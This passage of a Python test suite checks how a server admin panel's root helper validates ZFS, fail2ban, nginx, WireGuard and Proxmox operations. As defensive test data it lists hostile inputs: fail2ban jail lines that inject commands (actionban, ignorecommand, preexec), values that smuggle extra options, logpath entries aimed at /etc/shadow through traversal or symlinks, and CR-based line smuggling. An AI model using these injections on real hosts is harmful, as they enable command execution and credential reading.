    rejected('zfs-rollback ROOT', 'zfs-rollback', 'rpool/ROOT/pve-1@before-upgrade', expect='ROOT')
    rejected('zfs-rollback Mountpoint /', 'zfs-rollback', 'rpool/sys@x', expect='System')
    rejected('zfs-rollback Mountpoint unter /var', 'zfs-rollback', 'rpool/varlib@x', expect='System')
    rejected('zfs-rollback mountpoint=legacy', 'zfs-rollback', 'rpool/leg@x')
    rejected('zfs-clone Quelle ROOT', 'zfs-clone', 'rpool/ROOT/pve-1@x', 'rpool/ROOT/pve-2')
    rejected('zfs-clone Ziel in anderem Eltern-Dataset', 'zfs-clone', 'rpool/data/vm-100-disk-0@snap1', 'rpool/vm-105-disk-0',
             expect='Eltern-Dataset')
    rejected('zfs-clone Ziel unter ROOT', 'zfs-clone', 'rpool/data@x', 'rpool/ROOT')
    rejected('zfs-clone erbt Mountpoint /etc', 'zfs-clone', 'tank/data/vm-100-disk-0@x', 'tank/etc', expect='Eltern')
    rejected('zfs-clone erbt System-Mountpoint', 'zfs-clone', 'tank/data@x', 'tank/etc', expect='System')
    R.zfs_mp('rpool/broken', '')
    R.stub_argv(['zfs', 'get', '-H', '-o', 'value', 'mountpoint', 'rpool/broken'], rc=1)
    rejected('zfs-rollback Mountpoint nicht lesbar', 'zfs-rollback', 'rpool/broken@x', expect='nicht lesbar')
    R.calls()
    rc, _, err = h('zfs-clone', 'rpool/data@daily', 'rpool/clone-daily')
    ok(rc == 0 and argv_of(R.calls())[-1] == ['zfs', 'clone', 'rpool/data@daily', 'rpool/clone-daily'],
       'zfs-clone im selben Eltern-Dataset (Standard-Ziel der ZFS-Seite)', err)
    rc, _, err = h('zfs-clone', 'rpool@daily', 'rpool/clone-daily')
    ok(rc == 0, 'zfs-clone vom Pool-Root nach pool/clone-*', err)
    R.clear_stubs()
    R.write('/etc/cron.hourly/zfs-auto-snapshot', '#!/bin/sh\nexec zfs-auto-snapshot --quiet --syslog --label=hourly --keep=24 //\n', 0o755)
    rc, _, err = h('zfs-retention', 'hourly', '48')
    ok(rc == 0 and '--keep=48 ' in R.read('/etc/cron.hourly/zfs-auto-snapshot') and mode_of('/etc/cron.hourly/zfs-auto-snapshot') == 0o755,
       'zfs-retention behält Modus 0755', err)
    rejected('zfs-retention 0', 'zfs-retention', 'hourly', '0')
    rejected('zfs-retention fremder Pfad', 'zfs-retention', '/etc/cron.d/x', '5')


def t_f2b():
    print('fail2ban')
    R.calls()
    h('f2b-status')
    h('f2b-status', 'sshd')
    h('f2b-unban', 'sshd', '2a01:4f8::1')
    h('f2b-restart')
    ok(argv_of(R.calls()) == [['fail2ban-client', 'status'], ['fail2ban-client', 'status', 'sshd'],
                              ['fail2ban-client', 'set', 'sshd', 'unbanip', '2a01:4f8::1'], ['systemctl', 'restart', 'fail2ban']],
       'f2b-status / unban / restart')
    rejected('f2b Jail mit Leerzeichen', 'f2b-unban', 'sshd banip', '1.2.3.4')
    rejected('f2b IP ungültig', 'f2b-unban', 'sshd', '1.2.3.4 --help')
    rejected('f2b Jail mit Option', 'f2b-status', '--dp')
    R.calls()
    h('f2b-status', 'web.example')
    h('f2b-unban', 'web.example', '192.0.2.1')
    ok(argv_of(R.calls()) == [['fail2ban-client', 'status', 'web.example'],
                              ['fail2ban-client', 'set', 'web.example', 'unbanip', '192.0.2.1']],
       'f2b Jail mit Punkt (wie [web.example] in jail.local)')
    # f2b-write: jail.local through an allowlist, test + reload, restore on failure
    R.write('/etc/fail2ban/action.d/nftables.conf', '[Definition]\n')
    R.write('/etc/fail2ban/action.d/iptables-multiport.conf', '[Definition]\n')
    os.makedirs(R.p('/var/log/nginx'), exist_ok=True)
    J = '/etc/fail2ban/jail.local'
    good = ('# panel\n[DEFAULT]\nbanaction = nftables\nbantime = 1h\nfindtime = 10m ; comment\nmaxretry = 5\n'
            'bantime.increment = true\nbantime.factor = 2\nbantime.maxtime = 1w\n'
            'ignoreip = 127.0.0.1/8 ::1\n    10.0.0.0/8, fd00::/8\n\n'
            '[sshd]\nenabled = true\nport = ssh,2222\nprotocol = tcp\nfilter = sshd[mode=aggressive]\n'
            'logpath = %(sshd_log)s\nbackend = %(sshd_backend)s\nchain = INPUT\nmode = aggressive\n\n'
            '[nginx-http-auth]\nenabled: false\nport = http,https\nlogpath = /var/log/nginx/*error.log\n'
            '          /var/log/nginx/other.log\nbanaction = iptables-multiport\nbantime = -1\n')
    R.calls()
    rc, out, err = h('f2b-write', stdin=good)
    res = json.loads(out) if out.strip() else {}
    ok(rc == 0 and res.get('ok') and res.get('reloaded') and R.read(J) == good and mode_of(J) == 0o644
       and argv_of(R.calls()) == [['fail2ban-client', '-t'], ['systemctl', 'is-active', '--quiet', 'fail2ban'],
                                  ['fail2ban-client', 'reload']],
       'f2b-write schreibt jail.local, testet und lädt neu', out + err)
    if IS_ROOT:
        ok(R.exists(J) and owner_of(J) == (0, 0), 'f2b-write: jail.local root:root')
    good2 = good.replace('maxretry = 5', 'maxretry = 3')
    rc, out, err = h('f2b-write', stdin=good2)
    res = json.loads(out) if out.strip() else {}
    ok(rc == 0 and res.get('backup', '').startswith(J + '.bak-') and R.read(res['backup']) == good and R.read(J) == good2,
       'f2b-write mit Backup', out + err)
    R.stub_argv(['fail2ban-client', 'reload'], rc=1, out='ERROR reload\n')
    rc, out, err = h('f2b-write', stdin=good.replace('maxretry = 5', 'maxretry = 9'))
    res = json.loads(out) if out.strip() else {}
    baks = [f for f in os.listdir(R.p('/etc/fail2ban')) if f.startswith('jail.local.bak-')]
    ok(rc == 1 and res.get('ok') is False and res.get('restored') and R.read(J) == good2 and len(baks) == 1,
       'f2b-write: reload scheitert -> alte jail.local zurück (ohne neues Backup), ok:false', out + err)
    R.clear_stubs()
    R.stub_argv(['fail2ban-client', '-t'], rc=1, out='ERROR No section\n')
    R.calls()
    rc, out, err = h('f2b-write', stdin=good.replace('maxretry = 5', 'maxretry = 9'))
    ok(rc == 1 and R.read(J) == good2 and ['fail2ban-client', 'reload'] not in argv_of(R.calls()),
       'f2b-write: Konfigtest scheitert -> zurück, kein reload', out + err)
    os.unlink(R.p(J))
    rc, out, err = h('f2b-write', stdin=good)
    ok(rc == 1 and not R.exists(J), 'f2b-write: Konfigtest scheitert bei neuer Datei -> Datei wieder entfernt', out + err)
    R.clear_stubs()
    R.stub_argv(['systemctl', 'is-active', '--quiet', 'fail2ban'], rc=3)
    R.calls()
    rc, out, err = h('f2b-write', stdin=good)
    res = json.loads(out) if out.strip() else {}
    ok(rc == 0 and res.get('ok') and res.get('reloaded') is False and ['fail2ban-client', 'reload'] not in argv_of(R.calls()),
       'f2b-write: fail2ban gestoppt -> gespeichert und geprüft, kein reload', out + err)
    R.clear_stubs()
    os.symlink('/etc', R.p('/var/log/etc-link'))
    current = R.read(J)
    for name, text in {
        'action': '[sshd]\naction = %(action_mwl)s\n',
        'actionban': '[sshd]\nactionban = touch /tmp/pwn\n',
        'actionstart': '[sshd]\nactionstart = id\n',
        'ignorecommand': '[sshd]\nignorecommand = /bin/sh -c id\n',
        'Schlüssel mit exec': '[sshd]\npreexec = id\n',
        'Action groß': '[sshd]\nAction = iptables\n',
        'unbekannter Schlüssel': '[sshd]\ndestemail = a@b\n',
        'banaction mit Parametern': '[sshd]\nbanaction = nftables[actionban="id"]\n',
        'banaction unbekannt': '[sshd]\nbanaction = sendmail-whois\n',
        'banaction mit Pfad': '[sshd]\nbanaction = ../action.d/nftables\n',
        'port mit Anführungszeichen': '[sshd]\nport = 22", actionban="id\n',
        'port mit Klammer': '[sshd]\nport = 22]\n',
        'port mit %(': '[sshd]\nport = %(action_)s\n',
        'bantime mit %(': '[sshd]\nbantime = %(actionban)s\n',
        'logpath /etc/shadow': '[sshd]\nlogpath = /etc/shadow\n',
        'logpath mit ..': '[sshd]\nlogpath = /var/log/../etc/shadow\n',
        'logpath über Symlink': '[sshd]\nlogpath = /var/log/etc-link/shadow\n',
        'logpath relativ': '[sshd]\nlogpath = auth.log\n',
        'logpath-Fortsetzung außerhalb': '[sshd]\nlogpath = /var/log/auth.log\n  /etc/shadow\n',
        'logpath %(action)': '[sshd]\nlogpath = %(action_)s\n',
        'Fortsetzung bei port': '[sshd]\nport = ssh\n  , actionban = id\n',
        'filter mit Pfad': '[sshd]\nfilter = ../../tmp/x\n',
        'filter mit Parametern': '[sshd]\nfilter = sshd[failregex=x]\n',
        'Schlüssel vor Sektion': 'enabled = true\n',
        '[INCLUDES]': '[INCLUDES]\nbefore = /tmp/x.conf\n',
        'Sektion mit Leerzeichen': '[ss hd]\n',
        'Steuerzeichen': '[sshd]\nenabled = true\x0b\n',
        'Zeile ohne =': '[sshd]\nirgendwas\n',
    }.items():
        rejected('f2b-write ' + name, 'f2b-write', stdin=text)
    ok(R.read(J) == current, 'f2b-write: abgelehnte Inhalte ändern jail.local nicht')
    os.unlink(R.p('/var/log/etc-link'))
    # failed reload: the old file comes back with its own mode
    os.chmod(R.p(J), 0o600)
    R.stub_argv(['fail2ban-client', 'reload'], rc=1, out='ERROR reload\n')
    rc, out, err = h('f2b-write', stdin=current.replace('maxretry = 5', 'maxretry = 7'))
    ok(rc == 1 and R.read(J) == current and mode_of(J) == 0o600, 'f2b-write: Rücknahme behält den Dateimodus (0600)', out + err)
    R.clear_stubs()
    os.chmod(R.p(J), 0o644)
    # lines the admin wrote on the host (action, destemail) block nothing as
    # long as they stay unchanged; moved or new ones are refused
    admin = ('[DEFAULT]\ndestemail = admin@example.com\nbantime = 1h\n\n'
             '[sshd]\nenabled = true\naction = %(action_mwl)s\njournalmatch = _SYSTEMD_UNIT=ssh.service + _COMM=sshd\n\n'
             '[other]\nenabled = false\n')
    R.write(J, admin)
    rc, out, err = h('f2b-write', stdin=admin.replace('bantime = 1h', 'bantime = 2h'))
    ok(rc == 0 and 'bantime = 2h' in R.read(J), 'f2b-write: unveränderte Admin-Zeilen (action, destemail) blockieren nicht', out + err)
    cur = R.read(J)
    rejected('f2b-write action in andere Sektion verschoben', 'f2b-write',
             stdin=cur + 'action = %(action_mwl)s\n')
    rejected('f2b-write action geändert', 'f2b-write', stdin=cur.replace('%(action_mwl)s', '%(action_mw)s'))
    rejected('f2b-write destemail geändert', 'f2b-write', stdin=cur.replace('admin@example.com', 'x@evil.example'))
    rejected('f2b-write journalmatch mit Steuerzeichen-Ersatz', 'f2b-write', stdin='[sshd]\njournalmatch = a;b\n')
    # a lone CR ends a line for fail2ban (configparser), not for the check
    for name, text in {
        'CR in ignoreip': '[sshd]\nenabled = true\nignoreip = 127.0.0.1\rignorecommand:/bin/sh x\n',
        'CR im Kommentar': '[sshd]\n# x\raction = iptables-multiport[name=x]\nenabled = true\n',
        'CR in Fortsetzungszeile': '[sshd]\nignoreip = 127.0.0.1\n    10.0.0.0/8\rbantime:-1\n',
        'CR am Zeilenende allein': '[sshd]\nenabled = true\r',
    }.items():
        rejected('f2b-write ' + name, 'f2b-write', stdin=text)
    rc, out, err = h('f2b-write', stdin=cur.replace('\n', '\r\n'))
    ok(rc == 0 and '\r' not in R.read(J), 'f2b-write: CRLF wird weiter angenommen und als LF geschrieben', out + err)
    ok(R.read(J) == cur, 'f2b-write: abgelehnte Änderungen an Admin-Zeilen lassen die Datei unverändert')
    # multi-line admin entry (action with continuation line): passes only as a whole
    multi = ('[DEFAULT]\nbantime = 1h\n\n[postfix]\nenabled = true\n'
             'action = iptables-multiport[name=postfix, port=smtp]\n'
             '         # comment in between\n'
             '         sendmail-whois[name=postfix, dest=admin@example.com]\n'
             'maxretry = 3\n')
    R.write(J, multi)
    rc, out, err = h('f2b-write', stdin=multi.replace('bantime = 1h', 'bantime = 3h'))
    ok(rc == 0 and 'bantime = 3h' in R.read(J), 'f2b-write: unveränderter mehrzeiliger Admin-Eintrag blockiert nicht', out + err)
    cur = R.read(J)
    rejected('f2b-write Fortsetzung an Admin-action angehängt', 'f2b-write',
             stdin=cur.replace('dest=admin@example.com]\n', 'dest=admin@example.com]\n         sendmail[name=x]\n'))
    rejected('f2b-write Fortsetzung der Admin-action geändert', 'f2b-write',
             stdin=cur.replace('sendmail-whois[', 'sendmail-whois-lines['))
    rejected('f2b-write Fortsetzung der Admin-action entfernt', 'f2b-write',
             stdin=cur.replace('         sendmail-whois[name=postfix, dest=admin@example.com]\n', ''))
    ok(R.read(J) == cur, 'f2b-write: geänderte mehrzeilige Admin-Einträge werden abgelehnt')
    R.write('/var/log/fail2ban.log', ''.join('line %d\n' % i for i in range(200)))
    rc, out, _ = h('f2b-log')
    ok(rc == 0 and out.splitlines()[0] == 'line 120' and len(out.splitlines()) == 80, 'f2b-log letzte 80 Zeilen')
    R.write('/var/log/fail2ban.log', ''.join('line %d\n' % i for i in range(100000)))
    rc, out, _ = h('f2b-log')
    ok(rc == 0 and out.splitlines() == ['line %d' % i for i in range(99920, 100000)], 'f2b-log: großes Log, nur das Ende')


def t_unit(mod):
    print('Validierung (Modul)')
    mod.TEST_ROOT = R.dir  # paths (log dir, realpath checks) inside the fake root
    ok(mod.validate_jail_local('[sshd]\n# x\raction = y\n') is not None, 'fail2ban: validate_jail_local lehnt einzelnes CR selbst ab')
    # nginx tokenizer/validator equals PHP behaviour for generated configs
    ok(mod.validate_nginx_site('server {\n    listen 80;\n    location / {\n        proxy_set_header Host $host;\n        proxy_pass http://x;\n    }\n}\n') is None,
       'nginx: generierte Config gültig')
    ok(mod.validate_nginx_site('server { include snippets/fastcgi-php.conf; }') is None, 'nginx: snippets include gültig')
    ok(mod.validate_nginx_site('server { error_log "/var/log/nginx/x.log" warn; }') is None, 'nginx: quoted Log-Pfad gültig')
    ok(mod.validate_nginx_site("server { error_log '/etc/x'; }") is not None, 'nginx: quoted fremder Log-Pfad abgelehnt')
    ok(mod.wg_hook_value_ok('ip6tables -t nat -A POSTROUTING -o vmbr0 -j MASQUERADE; resolvconf -d tun.wg0 -m 0 -x'),
       'wg: erlaubte Hooks (Allowlist wie PHP)')
    ok(not mod.wg_hook_value_ok('iptables -A INPUT -j ACCEPT'), 'wg: INPUT-Regel nicht auf Allowlist')
    for path in ['/cluster/firewall/rules', '/nodes/pve-01/firewall/options', '/nodes/pve1/lxc/100/status/current',
                 '/nodes/pve1/qemu/999999999/config', '/nodes/pve1/subscription', '/nodes/host.example.com/lxc']:
        try:
            mod.pvesh_match('get', path)
            good = True
        except mod.Reject:
            good = False
        ok(good, 'pvesh get erlaubt: ' + path)
    for bad in ['/nodes/pve1/lxc/100/../../../access', '/nodes//lxc', '/nodes/pve1/lxc/0100/config', '/version']:
        try:
            mod.pvesh_match('get', bad)
            good = False
        except mod.Reject:
            good = True
        ok(good, 'pvesh get abgelehnt: ' + bad)
    for addr in ['80', '[::]:80', '127.0.0.1:8080', '*:443', '10.0.0.1', '[2001:db8::1]']:
        ok(mod.nginx_listen_addr_ok(addr), 'nginx listen erlaubt: ' + addr)
    for addr in ['unix:/run/x.sock', '*', '0', '65536', 'localhost:80', '[::1', '1.2.3.4:', '[zz::1]:80', '999.1.1.1']:
        ok(not mod.nginx_listen_addr_ok(addr), 'nginx listen abgelehnt: ' + addr)
    for mp, expect in [('/', True), ('//', True), ('/etc', True), ('/var/lib/vz', True), ('/lib64', True), ('/usr/', True),
                       ('/rpool/data', False), ('/variable', False), ('/etcetera', False), ('none', False), ('-', False)]:
        ok(mod.system_mount(mp) is expect, 'zfs System-Mountpoint %s -> %s' % (mp, expect))
    ok(mod.wg_chars_ok('[Interface]\r\n\tPostUp = x # Jürgen\n') and not mod.wg_chars_ok('PostUp = x\u00a0\n')
       and not mod.wg_chars_ok('PostUp = x\x0c\n'), 'wg: Zeichenprüfung (Kommentar ja, Code nein)')
    # Every config nginxBuildSiteConfig() (api/nginx.php) generates must pass the helper.
    php = r'''
require $argv[1];
$out = [];
foreach ([['ssl' => false], ['ssl' => true, 'forceSsl' => true], ['ssl' => true, 'forceSsl' => false, 'ws' => true,
          'maxUpload' => 100, 'timeout' => 300], ['stage' => true, 'maxUpload' => 0]] as $o) {
    $out[] = nginxBuildSiteConfig($o + ['domains' => ['a.example.com', 'b.example.com'], 'aliases' => ['c.example.com'],
                                        'target' => 'http://10.0.0.5:8080', 'mainDomain' => 'a.example.com']);
}
echo json_encode($out);
'''
    try:
        gen = json.loads(subprocess.run(['php', '-r', php, os.path.join(REPO, 'api', 'nginx.php')],
                                        stdout=subprocess.PIPE, check=True).stdout)
    except (OSError, subprocess.CalledProcessError, ValueError) as exc:
        gen = []
        print('  (php nicht verfügbar: %s)' % exc)
    for i, conf in enumerate(gen):
        ok(mod.validate_nginx_site(conf) is None, 'nginx: nginxBuildSiteConfig-Variante %d gültig' % i,
           str(mod.validate_nginx_site(conf)))
    ok(mod.valid_cidr_list('10.0.0.0/24, fd00::/64') and not mod.valid_cidr_list('10.0.0.0/24,') , 'wg: CIDR-Liste')
    ok(not mod.valid_ip('fe80::1%eth0'), 'IP mit Zonen-ID abgelehnt')


def t_php_crosscheck(mod):
    """Every verb the PHP code calls must exist; every pvesh path pattern in PHP
    must match the helper's table for a sample node/VMID."""
    print('PHP-Abgleich')
    php = ''
    for d in ('api', '.'):
        for f in sorted(os.listdir(os.path.join(REPO, d))):
            if f.endswith('.php'):
                with open(os.path.join(REPO, d, f)) as fh:
                    php += fh.read()
    verbs = set(re.findall(r"(?:runRootHelper|nginxSystemRun|aptRepoHelper)\('([a-z0-9-]+)'", php))
    verbs |= set(re.findall(r"nginxSystemWriteFile\([^;]*?'([a-z0-9-]+)', \[", php))
    missing = sorted(v for v in verbs if v not in mod.VERBS)
    ok(not missing and len(verbs) > 40, 'alle %d Verben aus PHP existieren im Helper' % len(verbs), missing)
    leftovers = re.findall(r'.*(?:[\'"]sudo -n |sudo [a-z/]|buildSudoCommand\(\[(?!LITE_UPDATER|PAM_HELPER|\$)).*', php)
    leftovers = [l.strip() for l in leftovers if not l.strip().startswith(('//', '*', '#'))
                 and 'function buildSudoCommand' not in l and 'login_hint' not in l and 'sudo fehlt' not in l]
    ok(not leftovers, 'keine direkten sudo-Aufrufe mehr in PHP', '\n'.join(leftovers))
    # pvesh paths used in PHP: substitute sample values and check them.
    paths = set(re.findall(r'pve(?:Get|Create|Set|Delete)\("([^"]+)"', php))
    paths |= set(re.findall(r"pve(?:Get|Create|Set|Delete)\('([^']+)'", php))
    paths |= set(re.findall(r"'pvesh-(?:get|create|set|delete)', (?:pveArgs\()?\[?\"([^\"]+)\"", php))
    php = re.sub(r"pveDo\('(create|set|delete)', ", lambda m: 'pve' + m.group(1).capitalize() + '(', php).replace('pveTry(', 'pveGet(')
    methods = {'Get': 'get', 'Create': 'create', 'Set': 'set', 'Delete': 'delete'}
    calls = re.findall(r'pve(Get|Create|Set|Delete)\("((?:[^"\\]|\\.)+)"', php)
    calls += re.findall(r"pve(Get|Create|Set|Delete)\('([^']+)'", php)
    calls += [(m.capitalize(), p) for m, p in re.findall(r"'pvesh-(get|create|set|delete)', (?:pveArgs\()?\[?[\"']([^\"']+)[\"']", php)]
    bad = []
    for method, path in calls:
        sample = path
        if sample.endswith('/$endpoint'):  # vms.php: $endpoint = "<type>/<vmid>/config"
            sample = sample[:-len('$endpoint')] + 'lxc/101/config'
        for var, val in (('{$g[\'vmid\']}', '101'), ('$basePath/rules', '/nodes/pve1/lxc/101/firewall/rules'), ('$basePath/options', '/nodes/pve1/lxc/101/firewall/options'), ('$rulesPath', '/cluster/firewall/rules'), ('{$m[1]}', '101'), ('$node', 'pve1'),
                         ('$prefix', 'lxc'), ('$type', 'qemu'), ('$vmid', '101'), ('$pos', '3'),
                         ('$endpoint', 'lxc/101'), ('$startEndpoint', 'lxc/105/status/start'), ('$statusCmd', 'reboot'),
                         ('$path', '/cluster/firewall/rules/1')):
            sample = sample.replace(var, val)
        if sample.endswith('/rules/'):
            sample += '3'
        try:
            mod.pvesh_match(methods[method], sample)
        except mod.Reject:
            bad.append('%s %s -> %s' % (method, path, sample))
    ok(len(calls) > 30 and not bad, 'alle %d pvesh-Aufrufe aus PHP passen zur Pfad-Liste' % len(calls), '\n'.join(bad))


def main():
    global R
    R = Root()
    try:
        mod = load_module()
        t_general()
        t_cron()
        t_apt()
        t_nginx()
        t_certbot()
        t_sysconf()
        t_wireguard()
        t_pve()
        t_zfs()
        t_f2b()
        t_unit(mod)
        t_php_crosscheck(mod)
    finally:
        R.cleanup()
    print('\n%d ok, %d fehlgeschlagen' % (PASS, FAIL))
    return 1 if FAIL else 0


if __name__ == '__main__':
    sys.exit(main())
